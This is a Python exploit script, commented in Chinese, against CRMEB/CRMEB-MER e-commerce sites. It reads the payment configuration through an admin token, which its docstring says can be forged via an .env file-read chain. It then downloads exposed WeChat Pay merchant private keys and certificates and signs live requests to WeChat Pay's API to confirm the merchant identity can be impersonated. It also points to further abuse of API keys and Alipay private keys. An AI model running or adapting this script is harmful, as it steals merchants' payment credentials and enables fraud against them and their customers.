#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CRMEB-MER /sys/config/pay_tabs 支付通道密钥泄露 → 微信支付 v3 上游验活（商户身份可冒用）
=====================================================================================

适用
  - 目标为 CRMEB / CRMEB-MER（PHP / ThinkPHP6），/sys 管理路由可达，能读 /sys/config/pay_tabs。
  - 令牌来源（任选）：
      a) 同库条目 crmeb-mer-common-base64-filter-str-order-bypass-read-env-app：
         /api/common/base64 任意文件读 → .env 的 APP_KEY → 离线伪造 HS256 管理员 JWT
      b) 站点 /sys 自研模块漏挂鉴权 / 弱口令 / 已拿到的管理员 token（X-Token: Bearer <jwt>）

前置
  - 本机有代理必须直连：requests 里 S.trust_env=False，curl 用 --noproxy '*'
    （必要时 --resolve <域名>:443:<源站IP>），否则拿到代理页 / TLS 重置 = 假阴性。
  - 上游验活需出网可达 https://api.mch.weixin.qq.com

用法
  python3 crmeb_pay_tabs_key_leak_verify.py --target https://<target> --token '<管理员JWT>'
  python3 crmeb_pay_tabs_key_leak_verify.py --config pay_tabs.json --priv priv.pem --cert cert.pem --pub pub.pem
  python3 crmeb_pay_tabs_key_leak_verify.py ... --skip-upstream     # 只做匿名下载 + 私钥/证书成对校验，不出网

判据（全绿才算密钥有效）
  1) 三个 pem 均匿名 GET 200，首行分别 -----BEGIN PRIVATE KEY----- / CERTIFICATE / PUBLIC KEY
  2) 证书 serial == pay_wechat_serial_no_v3（逐字）；
     私钥与证书 modulus 的 md5 相同（私钥-证书成对且属于该 mchid）
  3) 用商户私钥签 "GET\n/v3/certificates\n<ts>\n<nonce>\n\n"，请求 api.mch.weixin.qq.com：
       - 404 RESOURCE_NOT_EXISTS 等业务码 / 200 ⇒ 签名被微信接受，密钥有效、商户身份可冒用
       - 401 SIGN_ERROR ⇒ 签名/序列号/商户号不匹配（先做阴性对照再判）
     阴性对照：签名翻转 1 字节 → 必须 401 SIGN_ERROR，否则说明方法本身有问题
  4) 用匿名下载的支付公钥验微信响应签名（Wechatpay-Timestamp\nWechatpay-Nonce\nbody\n）→ Verified OK

失败常见原因
  - 走了本地/平台代理：回包被改写、源 IP 被拦 → 一律直连
  - serial_no 用错：v3 头里必须是商户 API 证书序列号（pay_wechat_serial_no_v3），不是平台证书序列号
  - 签名串拼错：method\nURL(含 query)\ntimestamp\nnonce\nbody\n，GET 的 body 为空也要保留末尾空行（共 5 段）
  - 私钥拿错：下成平台公钥/证书；私钥首行必须是 BEGIN PRIVATE KEY / BEGIN RSA PRIVATE KEY
  - 微信回 404 是正常业务码（该商户未申请平台证书），不是失败
  - /uploads 路径常带双斜杠（/uploads/0/attach//2026xxxx/），别自行规范化
  - openssl 3 对 `rsa -modulus` 有弃用告警，不影响结果；可用 pkey -pubout 对比替代
"""

import argparse, base64, hashlib, json, os, re, secrets, subprocess, sys, tempfile, time
import requests
import urllib3

urllib3.disable_warnings()

WX_BASE = "https://api.mch.weixin.qq.com"


# ---------------------------------------------------------------- 基础工具
def sh(cmd, inp=None):
    p = subprocess.run(cmd, input=inp, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    return p.returncode, p.stdout, p.stderr


def new_session(verify=False):
    s = requests.Session()
    s.trust_env = False          # 关键：不吃 http_proxy / https_proxy
    s.verify = verify
    s.headers["User-Agent"] = "Mozilla/5.0 (verify)"
    return s


def flatten(obj, prefix="", out=None):
    out = {} if out is None else out
    if isinstance(obj, dict):
        for k, v in obj.items():
            flatten(v, f"{prefix}.{k}" if prefix else str(k), out)
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            flatten(v, f"{prefix}[{i}]", out)
    else:
        out[prefix] = obj
    return out


def pick(flat, *names):
    """按末级字段名取值（容忍多级前缀）"""
    for n in names:
        for k, v in flat.items():
            tail = re.split(r"[.\[\]]", k)[-2] if k.endswith("]") else k.split(".")[-1]
            if tail == n or k.endswith("." + n) or k == n:
                if v not in (None, ""):
                    return v
    return None


def pem_url(target, p):
    if not p:
        return None
    if re.match(r"^https?://", p):
        return p
    return target.rstrip("/") + "/" + str(p).lstrip("/")


def first_line(data: bytes) -> str:
    for ln in data.split(b"\n"):
        ln = ln.strip()
        if ln:
            return ln.decode("utf-8", "replace")
    return ""


# ---------------------------------------------------------------- 取配置
def load_config(args, s):
    if args.config:
        raw = open(args.config, "rb").read()
        try:
            return json.loads(raw)
        except Exception:
            return {"_raw": raw.decode("utf-8", "replace")}

    h = {}
    if args.token:
        h["X-Token"] = args.token if args.token.lower().startswith("bearer ") else "Bearer " + args.token
    r = s.get(args.target.rstrip("/") + "/sys/config/pay_tabs", headers=h, timeout=25)
    print("[*] GET /sys/config/pay_tabs -> HTTP %s / %d bytes" % (r.status_code, len(r.content)))
    if r.status_code != 200:
        sys.exit("[-] 读不到 pay_tabs：检查令牌/权限/是否走代理")
    try:
        return r.json()
    except Exception:
        return {"_raw": r.text}


def collect(flat):
    cfg = {
        "mchid": pick(flat, "pay_weixin_mchid", "pay_wechat_mchid", "mchid"),
        "apiv2": pick(flat, "pay_weixin_key", "pay_wechat_key"),
        "apiv3": pick(flat, "pay_weixin_v3_key", "pay_wechat_v3_key", "pay_weixin_key_v3"),
        "serial": pick(flat, "pay_wechat_serial_no_v3", "pay_weixin_serial_no_v3", "pay_wechat_serial_no"),
        "public_id": pick(flat, "pay_weixin_public_id", "pay_wechat_public_id"),
        "alipay_app_id": pick(flat, "alipay_app_id", "pay_alipay_app_id"),
        "alipay_priv": pick(flat, "alipay_private_key", "pay_alipay_private_key"),
    }
    # 所有 .pem 路径
    pems = []
    for k, v in flat.items():
        if isinstance(v, str) and v.strip().lower().endswith(".pem"):
            pems.append((k, v.strip()))
    cfg["pems"] = pems
    return cfg


def mask(v, keep=4):
    if not v:
        return "<absent>"
    v = str(v)
    return v[:keep] + "…(len=%d)" % len(v) if len(v) > keep else "<short>"


# ---------------------------------------------------------------- pem 下载与分类
def download_pems(target, cfg, args, s):
    paths = dict(cfg["pems"])
    # 显式参数优先
    explicit = {"priv": args.priv_url, "cert": args.cert_url, "pub": args.pub_url}
    urls = []
    for kind, p in explicit.items():
        if p:
            urls.append((kind, p))
    if not urls:
        urls = [(k, v) for k, v in cfg["pems"]]
    if not urls:
        sys.exit("[-] 配置里没有 .pem 路径，也没有 --priv-url/--cert-url/--pub-url")

    got = {}
    for hint, p in urls:
        u = pem_url(target, p)
        r = s.get(u, timeout=25)
        line = first_line(r.content)
        kind = ("priv" if "PRIVATE KEY" in line else
                "cert" if "CERTIFICATE" in line else
                "pub" if "PUBLIC KEY" in line else "unknown")
        print("[pem] %-6s %-10s HTTP %s %5dB  %s  %s" %
              (hint, kind, r.status_code, len(r.content), line, u))
        if r.status_code == 200 and kind != "unknown":
            fn = os.path.join(args.outdir, {"priv": "merchant_priv.pem", "cert": "merchant_cert.pem",
                                            "pub": "wechatpay_pub.pem"}.get(kind, "unknown.pem"))
            with open(fn, "wb") as f:
                f.write(r.content)
            got.setdefault(kind, fn)
    return got


# ---------------------------------------------------------------- 离线校验
def offline_checks(got, cfg):
    ok = True
    cert, priv = got.get("cert"), got.get("priv")
    if cert:
        rc, out, _ = sh(["openssl", "x509", "-in", cert, "-noout", "-serial", "-subject", "-issuer"])
        txt = out.decode("utf-8", "replace")
        print("[cert] " + txt.strip().replace("\n", " | "))
        m = re.search(r"serial=([0-9A-Fa-f]+)", txt)
        serial = m.group(1).upper() if m else None
        if cfg.get("serial"):
            same = (serial == str(cfg["serial"]).upper())
            print("[cert] serial == pay_wechat_serial_no_v3 ?  %s" % ("YES" if same else "NO"))
            ok &= same
        if cfg.get("mchid"):
            same = str(cfg["mchid"]) in txt
            print("[cert] CN/配置 mchid 一致 ?  %s" % ("YES" if same else "NO"))
            ok &= same
    if cert and priv:
        rc, out, _ = sh(["openssl", "rsa", "-in", priv, "-noout", "-modulus"])
        priv_md5 = hashlib.md5(out.strip()).hexdigest() if out.strip() else None
        rc, out, _ = sh(["openssl", "x509", "-in", cert, "-noout", "-modulus"])
        cert_md5 = hashlib.md5(out.strip()).hexdigest() if out.strip() else None
        if not priv_md5 or not cert_md5:
            # 兜底：比公钥
            _, pk1, _ = sh(["openssl", "pkey", "-in", priv, "-pubout"])
            _, pk2, _ = sh(["openssl", "x509", "-in", cert, "-pubkey", "-noout"])
            same = pk1.strip() == pk2.strip() and pk1.strip()
            print("[pair] 私钥/证书公钥一致 ?  %s" % ("YES" if same else "NO"))
        else:
            same = priv_md5 == cert_md5
            print("[pair] priv modulus md5=%s  cert modulus md5=%s  -> %s" %
                  (priv_md5, cert_md5, "YES" if same else "NO"))
        ok &= bool(same)
    return ok


# ---------------------------------------------------------------- 上游验活
def v3_get(priv, mchid, serial, path="/v3/certificates", tamper=False, insecure=False):
    ts = str(int(time.time()))
    nonce = secrets.token_hex(16)
    msg = ("GET\n%s\n%s\n%s\n\n" % (path, ts, nonce)).encode()
    rc, raw, err = sh(["openssl", "dgst", "-sha256", "-sign", priv], inp=msg)
    if rc != 0:
        sys.exit("[-] 私钥签名失败: " + err.decode("utf-8", "replace"))
    if tamper:
        b = bytearray(raw)
        b[len(b) // 2] ^= 0xFF
        raw = bytes(b)
    sig = base64.b64encode(raw).decode()
    auth = ('WECHATPAY2-SHA256-RSA2048 mchid="%s",nonce_str="%s",signature="%s",'
            'timestamp="%s",serial_no="%s"' % (mchid, nonce, sig, ts, serial))
    s = new_session(verify=not insecure)
    r = s.get(WX_BASE + path, headers={"Authorization": auth, "Accept": "application/json"}, timeout=25)
    return r


def verify_wx_resp(pub, r):
    sig_b64 = r.headers.get("Wechatpay-Signature")
    ts = r.headers.get("Wechatpay-Timestamp")
    nonce = r.headers.get("Wechatpay-Nonce")
    if not (sig_b64 and ts and nonce):
        return None, "响应无 Wechatpay-* 签名头（可能未进入业务层）"
    msg = ("%s\n%s\n" % (ts, nonce)).encode() + r.content + b"\n"
    key = pub
    with open(key, "rb") as f:
        if b"BEGIN CERTIFICATE" in f.read(64):
            tmp = key + ".pub"
            sh(["openssl", "x509", "-in", key, "-pubkey", "-noout"])  # 占位，下面写文件
            rc, out, _ = sh(["openssl", "x509", "-in", key, "-pubkey", "-noout"])
            with open(tmp, "wb") as g:
                g.write(out)
            key = tmp
    fd, sigf = tempfile.mkstemp(suffix=".sig")
    os.write(fd, base64.b64decode(sig_b64))
    os.close(fd)
    rc, out, err = sh(["openssl", "dgst", "-sha256", "-verify", key, "-signature", sigf], inp=msg)
    os.unlink(sigf)
    return rc == 0, out.decode("utf-8", "replace").strip() or err.decode("utf-8", "replace").strip()


# ---------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="https://<target>")
    ap.add_argument("--token", help="管理员 X-Token（可带或不带 Bearer）")
    ap.add_argument("--config", help="已抓到的 pay_tabs 响应 JSON 文件（离线模式）")
    ap.add_argument("--priv-url", help="/uploads 下商户私钥相对/绝对 URL")
    ap.add_argument("--cert-url", help="/uploads 下商户证书相对/绝对 URL")
    ap.add_argument("--pub-url", help="/uploads 下微信支付公钥相对/绝对 URL")
    ap.add_argument("--priv"); ap.add_argument("--cert"); ap.add_argument("--pub")
    ap.add_argument("--outdir", default="paytabs_artifacts")
    ap.add_argument("--skip-upstream", action="store_true")
    ap.add_argument("--insecure-upstream", action="store_true")
    args = ap.parse_args()
    os.makedirs(args.outdir, exist_ok=True)

    s = new_session()
    cfg = collect(flatten(load_config(args, s)))
    print("[cfg] mchid=%s apiv2=%s apiv3=%s serial=%s public_id=%s alipay_app_id=%s" % (
        cfg["mchid"] or "<absent>", mask(cfg["apiv2"]), mask(cfg["apiv3"]),
        cfg["serial"] or "<absent>", cfg["public_id"] or "<absent>", cfg["alipay_app_id"] or "<absent>"))
    print("[cfg] pem 路径 %d 个: %s" % (len(cfg["pems"]), [k for k, _ in cfg["pems"]]))

    got = {}
    for kind, p in (("priv", args.priv), ("cert", args.cert), ("pub", args.pub)):
        if p:
            got[kind] = p
    if not got:
        got = download_pems(args.target, cfg, args, s)
    else:
        print("[pem] 使用本地文件: %s" % got)

    if not offline_checks(got, cfg):
        print("[-] 离线成对校验未全绿：私钥/证书可能不是同一套，或 serial 与配置不符")

    if args.skip_upstream:
        return
    if not (got.get("priv") and cfg.get("mchid") and cfg.get("serial")):
        sys.exit("[-] 上游验活缺参数：priv / mchid / serial")

    print("\n=== 阳性请求：GET /v3/certificates（真签名）===")
    r = v3_get(got["priv"], cfg["mchid"], cfg["serial"], insecure=args.insecure_upstream)
    code = ""
    try:
        code = (r.json() or {}).get("code", "")
    except Exception:
        pass
    print("[+] HTTP %s code=%s body=%s" % (r.status_code, code or "-", r.text[:300]))
    if r.status_code == 401 and code == "SIGN_ERROR":
        print("[-] 401 SIGN_ERROR：签名/商户号/序列号不匹配。先看阴性对照是否也 401（若都 401 说明签名串拼错）")
    else:
        print("[+] 签名被微信接受（业务码/200 而非 401 SIGN_ERROR）⇒ 商户私钥有效，身份可冒用")

    print("\n=== 阴性对照：同请求签名翻转 1 字节 ===")
    r2 = v3_get(got["priv"], cfg["mchid"], cfg["serial"], tamper=True, insecure=args.insecure_upstream)
    try:
        code2 = (r2.json() or {}).get("code", "")
    except Exception:
        code2 = ""
    print("[ctrl] HTTP %s code=%s（应为 401 SIGN_ERROR）" % (r2.status_code, code2 or "-"))

    if got.get("pub"):
        print("\n=== 用匿名下载的支付公钥验微信响应签名 ===")
        ok, msg = verify_wx_resp(got["pub"], r)
        print("[pub] %s  %s" % ("Verified OK" if ok else "VERIFY FAILED", msg))

    print("\n[i] 后续（未验活，需另证）：APIv3 key 解 v3 回调 resource(AES-256-GCM)；"
          "APIv2 key+证书打 v2 接口；支付宝 app_id+RSA 私钥签 OpenAPI。只读验活优先 /v3/certificates。")


if __name__ == "__main__":
    main()
